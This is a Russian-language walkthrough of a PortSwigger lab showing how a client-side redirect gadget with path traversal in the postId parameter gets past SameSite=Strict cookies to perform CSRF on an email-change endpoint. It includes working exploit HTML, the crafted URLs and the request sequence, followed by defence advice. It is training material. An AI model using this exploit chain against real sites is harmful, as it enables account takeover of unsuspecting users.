# 📘 PortSwigger Lab: SameSite Strict bypass via client-side redirect

<a id="top"></a>

> 🔗 **Лабораторная работа:** https://portswigger.net/web-security/learning-paths/csrf/csrf-bypassing-samesite-restrictions-using-on-site-gadgets/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect  
> 🎯 **Тема:** CSRF — обход SameSite=Strict через on-site гаджет (клиентский редирект)  
> 🧪 **Уровень:** Practitioner  
> ✅ **Статус:** Solved  
> 🛠 **Инструменты:** Burp Suite (Proxy, Repeater), Exploit Server, встроенный Chromium-браузер Burp  
> 🔑 **Учётные данные:** `wiener:peter`

---

## 📑 Содержание
- [📘 PortSwigger Lab: SameSite Strict bypass via client-side redirect](#-portswigger-lab-samesite-strict-bypass-via-client-side-redirect)
  - [📑 Содержание](#-содержание)
  - [🎯 Цель](#-цель)
  - [🧠 Краткая теория](#-краткая-теория)
  - [🧩 Ключевая идея](#-ключевая-идея)
  - [🗺 Схема атаки](#-схема-атаки)
  - [🔍 Шаг 1 — Анализ функции смены email](#-шаг-1--анализ-функции-смены-email)
  - [🔍 Шаг 2 — Анализ политики SameSite](#-шаг-2--анализ-политики-samesite)
  - [🔍 Шаг 3 — Поиск on-site гаджета](#-шаг-3--поиск-on-site-гаджета)
  - [🔍 Шаг 4 — Контроль цели редиректа](#-шаг-4--контроль-цели-редиректа)
  - [🔍 Шаг 5 — Обход SameSite-ограничений](#-шаг-5--обход-samesite-ограничений)
  - [🔍 Шаг 6 — Сборка финального эксплойта](#-шаг-6--сборка-финального-эксплойта)
  - [🔍 Шаг 7 — Доставка эксплойта жертве](#-шаг-7--доставка-эксплойта-жертве)
  - [📨 Примеры запросs](#-примеры-запросs)
  - [📥 Пример результата](#-пример-результата)
  - [🧾 Полная цепочка атаки](#-полная-цепочка-атаки)
  - [🔬 Почему атака сработала](#-почему-атака-сработала)
  - [🧠 Как думать как пентестер](#-как-думать-как-пентестер)
  - [❌ Типичные ошибки](#-типичные-ошибки)
  - [🛡 Защита](#-защита)
  - [✅ Чек-лист](#-чек-лист)
  - [🧾 Итог](#-итог)

---

<a id="goal"></a>
## 🎯 Цель
Функция смены email уязвима к CSRF. Сессионная cookie устанавливается с **явным SameSite=Strict**, поэтому никогда не прикладывается к кросс-сайтовым запросам. Задача:

1. Использовать exploit server для размещения HTML-страницы с CSRF-атакой.
2. Изменить email жертвы через CSRF.

<a id="theory"></a>
## 🧠 Краткая теория
`SameSite=Strict` запрещает браузеру прикладывать cookie к **любому** кросс-сайтовому запросу — строже, чем Lax, который всё же разрешает top-level GET-навигации.

Однако Strict применяется только к запросам, которые браузер считает **кросс-сайтовыми**. Если целевой сайт предоставляет **on-site гаджет** — например, клиентский редирект, строящий цель из атакующим-контролируемого ввода, — вредоносный вторичный запрос отправляется **со страницы самого целевого сайта**. Для браузера это обычная same-site top-level навигация, поэтому **все cookie прикладываются независимо от SameSite-ограничений**.

Важно: это работает только с **клиентскими** редиректами (JavaScript `location = ...`). **Серверные** редиректы (HTTP 302) SameSite не обходят: браузер помнит, что изначальный запрос был кросс-сайтовым, и применяет cookie-ограничения к запросу, следующему за редиректом.

<a id="idea"></a>
## 🧩 Ключевая идея
Цепочка из трёх слабостей:

1. **Нет CSRF-токена** на `POST /my-account/change-email`.
2. **SameSite=Strict** блокирует кросс-сайтовые запросы — но только кросс-*сайтовые*.
3. **On-site гаджет:** `/post/comment/confirmation?postId=X` использует `commentConfirmationRedirect.js` для клиентского редиректа из параметра `postId`. Path traversal (`postId=1/../../my-account/change-email?email=...`) заставляет гаджет отправить same-site GET на endpoint смены email.

Браузер жертвы проходит цепочку: страница эксплойта → URL гаджета (кросс-сайтовый, без cookie — нормально) → клиентский редирект на `/my-account/change-email?...` (same-site, cookie приложены) → email изменён.

<a id="attack-scheme"></a>
## 🗺 Схема атаки
1. **Разведка:** Перехват `POST /my-account/change-email` — нет непредсказуемых токенов.
2. **Анализ:** Ответ `POST /login` ставит сессионную cookie с явным `SameSite=Strict`.
3. **Гаджет:** Постинг комментария редиректит через `/post/comment/confirmation?postId=x`, обработка клиентская (импортированный JS); `postId` питает цель редиректа.
4. **Контроль:** `?postId=foo` → редирект на `/post/foo`; `?postId=1/../../my-account` → страница аккаунта.
5. **Проверка метода:** Endpoint смены email принимает и GET → пейлоад собирается как GET внутри пути редиректа.
6. **Эксплойт:** `document.location` на URL гаджета с traversal + закодированным query-пейлоадом.
7. **Тест и доставка:** View exploit на себе → email изменён → Deliver to victim → решено.

<a id="step1"></a>
## 🔍 Шаг 1 — Анализ функции смены email
Авторизовался под `wiener:peter` в браузере Burp и изменил email. В Proxy > HTTP history изучил запрос:

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_WIENER
Content-Type: application/x-www-form-urlencoded

email=test@test.com
```

**Нет CSRF-токена и других непредсказуемых параметров** — потенциальный CSRF, если удастся обойти SameSite-ограничения.

<a id="step2"></a>
## 🔍 Шаг 2 — Анализ политики SameSite
Посмотрел ответ на `POST /login`:

```http
Set-Cookie: session=SESSION_WIENER; SameSite=Strict
```

Сервер **явно задаёт `SameSite=Strict`** — сессионная cookie никогда не отправляется в кросс-сайтовых запросах. Классический CSRF (автосабмит-форма, прямой `document.location` на endpoint) не унесёт cookie.

<a id="step3"></a>
## 🔍 Шаг 3 — Поиск on-site гаджета
В браузере перешёл в блог-пост и оставил произвольный комментарий. Наблюдал:

1. Сначала переход на страницу подтверждения: `GET /post/comment/confirmation?postId=x`.
2. Через несколько секунд — автоматический возврат на блог-пост.

В Proxy history обнаружил, что редирект обрабатывается **клиентски** импортированным файлом `/resources/js/commentConfirmationRedirect.js`. Изучение JS показало: он использует query-параметр **`postId`** для динамического построения пути редиректа.

<a id="step4"></a>
## 🔍 Шаг 4 — Контроль цели редиректа
Скопировал URL подтверждения и открыл его с произвольным `postId`:

```
/post/comment/confirmation?postId=foo
```

Наблюдал рендер страницы подтверждения, затем клиентский JS-редирект на `/post/foo` — инъецированная строка попадает в путь редиректа.

Затем инъецировал path traversal, чтобы цель редиректа указывала на страницу аккаунта:

```
/post/comment/confirmation?postId=1/../../my-account
```

Браузер нормализовал URL и успешно привёл на страницу аккаунта.

*Вывод: `postId` позволяет инициировать same-site GET-запрос к **произвольному endpoint** целевого сайта.*

<a id="step5"></a>
## 🔍 Шаг 5 — Обход SameSite-ограничений
На exploit server создал скрипт, заставляющий браузер жертвы перейти на URL гаджета:

```html
<script>
    document.location = "https://LAB-ID.web-security-academy.net/post/comment/confirmation?postId=../my-account";
</script>
```

Сохранил и просмотрел эксплойт. Наблюдал: после клиентского редиректа страница аккаунта открылась **авторизованной**.

*Вывод: браузер включил аутентифицированную сессионную cookie во второй (same-site) запрос, хотя изначальная навигация была инициирована с внешнего сайта. SameSite=Strict обойдён.*

<a id="step6"></a>
## 🔍 Шаг 6 — Сборка финального эксплойта
Отправил `POST /my-account/change-email` в Repeater → правый клик → **Change request method** → отправил эквивалентный GET. **Результат: endpoint принимает GET** для смены email.

Поскольку гаджет может инициировать только **GET-навигацию**, URL эксплойта кодирует запрос смены email в путь редиректа:

```html
<script>
    document.location = "https://LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1";
</script>
```

Детали:
- `postId=1/../../my-account/change-email` — path traversal до нужного endpoint.
- `?email=pwned%40web-security-academy.net` — параметр email, `@` URL-кодирован (`%40`).
- `%26submit=1` — амперсанд URL-кодирован как `%26`, чтобы остаться **внутри параметра `postId`** изначального запроса гаджета и не распарситься как отдельный параметр на этом этапе; браузер декодирует его при построении финального URL редиректа.
- `submit=1` — включён, так как endpoint ожидает его вместе с `email`.

Протестировал на себе: email изменился.

<a id="step7"></a>
## 🔍 Шаг 7 — Доставка эксплойта жертве
Сменил email в эксплойте на не совпадающий с текущим, сохранил и нажал «Deliver to victim». Через несколько секунд лаба решена.

<a id="requests"></a>
## 📨 Примеры запросs
**Легитимный запрос (защищён Strict)**
```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_VICTIM
Content-Type: application/x-www-form-urlencoded

email=attacker@web-security-academy.net
```

**On-site гаджет (клиентский редирект)**
```http
GET /post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1 HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

**Вторичный same-site запрос (cookie приложены)**
```http
GET /my-account/change-email?email=pwned@web-security-academy.net&submit=1 HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_VICTIM
```

<a id="response"></a>
## 📥 Пример результата
**Разведка**
- Ответ `POST /login` → `Set-Cookie: session=...; SameSite=Strict` → cookie не уходят в кросс-сайтовых запросах.

**Контроль гаджета**
- `?postId=foo` → клиентский редирект на `/post/foo` (управляемо).
- `?postId=1/../../my-account` → браузер нормализует, попадаем на страницу аккаунта.

**Проверка метода**
- `GET /my-account/change-email?email=...` → принят (endpoint поддерживает GET).

**Эксплойт**
- Кросс-сайтовая навигация на гаджет → клиентский редирект → same-site GET с сессионной cookie → email изменён.

<a id="attack-chain"></a>
## 🧾 Полная цепочка атаки
1. Смена email под wiener → подтверждение отсутствия CSRF-токена на `POST /my-account/change-email`.
2. Осмотр ответа `POST /login` → явный `SameSite=Strict`.
3. Постинг комментария → наблюдение клиентского редиректа через `/post/comment/confirmation?postId=x` и `/resources/js/commentConfirmationRedirect.js`.
4. Тест контроля `postId`: `foo` → `/post/foo`; `1/../../my-account` → страница аккаунта.
5. Repeater: Change request method → GET → endpoint принимает смену email по GET.
6. Эксплойт: `document.location` на `confirmation?postId=1/../../my-account/change-email?email=...%26submit=1`.
7. View exploit → проверка на себе → email изменён.
8. Свежий email → Deliver to victim → **Solved**.

<a id="breakdown"></a>
## 🔬 Почему атака сработала
- **Strict блокирует только кросс-сайтовые запросы:** клиентский редирект делает вредоносный запрос same-site top-level навигацией со страницы самого сайта — cookie-ограничения не применяются.
- **On-site гаджет с контролируемым вводом:** `postId` попадает прямо в путь редиректа — path traversal превращает гаджет в «пусковую установку» для произвольных endpoint'ов.
- **Клиентский, а не серверный:** серверный 302 сохранит кросс-сайтовый контекст и оставит SameSite-ограничения; JS-редирект «перерождает» запрос как same-site.
- **State-changing через GET:** endpoint принимает GET, поэтому навигационный гаджет может нести полный пейлоад (email + submit).
- **Нет CSRF-токена:** между атакующим и действием больше ничего нет.

<a id="pentester"></a>
## 🧠 Как думать как пентестер
1. **SameSite=Strict ≠ иммунитет:** ищи on-site гаджеты, инициирующие вторичные запросы.
2. **Различай клиентские и серверные редиректы:** только клиентские (JS) редиректы пере-контекстуализируют запрос как same-site.
3. **Изучай JS-логику редиректов:** импортированные скрипты, строящие URL из query-параметров (postId, next, url, returnTo) — главные кандидаты в гаджеты.
4. **Path traversal в параметрах редиректа:** `../` в параметре построения пути даёт доступ к любому endpoint, а не только валидным постам.
5. **Знай правила кодирования:** вложенные query-параметры требуют URL-кодирования внутреннего `&` (`%26`), чтобы пережить внешний запрос.
6. **Проверяй, принимает ли endpoint GET:** если да — навигационного гаджета достаточно; если нет — ищи method override или POST-гаджет.

<a id="mistakes"></a>
## ❌ Типичные ошибки
- **Прямая навигация на `/my-account/change-email?email=...` со страницы эксплойта:** изначальный запрос кросс-сайтовый — Strict срежет сессионную cookie; редирект-гаджет обязателен.
- **Использование серверного редиректа-гаджета:** браузер сохраняет кросс-сайтовый контекст через 302 — cookie остаётся заблокированной; нужен именно JS-редирект.
- **Забыт `%26` перед `submit=1`:** некодированный `&` завершит параметр `postId` изначального запроса гаджета — пейлоад сломается.
- **Забыт `%40` для `@`:** или сырой `@` внутри пути `postId` — может сломать парсинг конструируемого URL.
- **Не протестирован `postId=1/../../my-account` заранее:** без подтверждения контроля гаджета отладка полного пейлоада — гадание.
- **Одинаковый email в тесте и финальном эксплойте:** для жертвы используй свежий адрес.
- **Тестирование в не-Chromium браузере:** SameSite-дефолты различаются; используй встроенный Chromium Burp, как жертва.

<a id="defense"></a>
## 🛡 Защита
- **CSRF-токены** на всех state-changing запросах — основная защита; endpoints без токена падают перед гаджет-цепочками.
- **Не строить цели редиректов из сырого пользовательского ввода** — валидировать параметры `postId`/редиректа по whitelist; отклонять traversal-последовательности.
- **Избегать клиентских редиректов на невалидированных параметрах** — или ограничить их фиксированными безопасными путями.
- **Явный SameSite** (сохранить Strict, но не считать его единственной защитой).
- Проверка заголовков **Origin/Referer** для запросов, изменяющих состояние.
- Исправить **path traversal / open redirect** в гаджете — управляемый редирект сам по себе уязвимость.

<a id="checklist"></a>
## ✅ Чек-лист
- [ ] Подтверждено: нет CSRF-токена на POST /my-account/change-email
- [ ] Подтверждено: сессионная cookie явно SameSite=Strict
- [ ] Найден гаджет: клиентский редирект через /post/comment/confirmation?postId=x
- [ ] Подтверждён контроль postId над путём редиректа (foo → /post/foo)
- [ ] Подтверждён traversal: postId=1/../../my-account → страница аккаунта
- [ ] Подтверждено: endpoint принимает GET для смены email
- [ ] Эксплойт: document.location → URL гаджета с traversal + закодированным query-пейлоадом
- [ ] View exploit → проверка на себе → email изменён
- [ ] Свежий, не совпадающий email в финальном эксплойте
- [ ] Deliver to victim → лаба решена
- [ ] Статус: **Solved**

<a id="conclusion"></a>
## 🧾 Итог
Лаба демонстрирует, что SameSite=Strict блокирует только кросс-сайтовые запросы, а не запросы, повторно инициированные со страниц самого целевого сайта. On-site гаджет — клиентский редирект, чья цель строится из атакующим-контролируемого параметра `postId` — превращает кросс-сайтовый визит в same-site навигацию с сессией жертвы. В сочетании с GET-доступным endpoint'ом смены email без токена это даёт полный обход CSRF-защиты. Ключевой урок: cookie-ограничения вычисляются по-запросно, а не по цепочке — любой same-site гаджет, конструирующий запросы из пользовательского ввода, молча наследует аутентификацию жертвы.

⬆ [Вернуться к началу](#top)
